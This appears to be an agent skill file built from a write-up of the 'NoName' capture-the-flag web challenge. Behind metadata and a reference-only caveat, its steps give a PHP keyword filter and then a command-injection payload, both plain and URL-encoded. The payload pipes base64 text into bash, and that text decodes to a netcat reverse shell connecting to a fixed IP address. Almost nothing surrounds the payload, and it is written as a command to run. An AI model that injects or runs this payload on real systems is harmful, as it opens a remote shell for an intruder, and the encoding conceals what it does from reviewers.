---
id: challenge-noname-7842bf
name: NoName
description: NoName may appear easy, but not everything is always straightforward. Only local.txt and proof.txt are valid flags. Author: Yash Saxena Released on: Jul 20, 2020 Difficulty: Intermediate Overall difficulty for me: Very Hard
category: web
triggers: [noname, command_injection, unknown]
tools: [gobuster, burpsuite, curl, netcat, socat, python, strings, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-83c47d8e526b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# NoName

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-83c47d8e526b.json` (`TECH-3B67782588D44E9F`)
**Source validation:** `imported`

## When to use

- NoName
- command_injection
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
$word=array(";","&&","/","bin","&"," &&","ls","nc","dir","pwd");
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
|echo "cm0gL3RtcC9mO21rZmlmbyAvdG1wL2Y7Y2F0IC90bXAvZnwvYmluL3NoIC1pIDI+JjF8bmMgMTkyLjE2OC40OS4xMjkgNDQzID4vdG1wL2YK" | base64 -d | bash
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
%7Cecho%20%22cm0gL3RtcC9mO21rZmlmbyAvdG1wL2Y7Y2F0IC90bXAvZnwvYmluL3NoIC1pIDI%2BJjF8bmMgMTkyLjE2OC40OS4xMjkgNDQzID4vdG1wL2YK%22%20%7C%20base64%20-d%20%7C%20bash
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
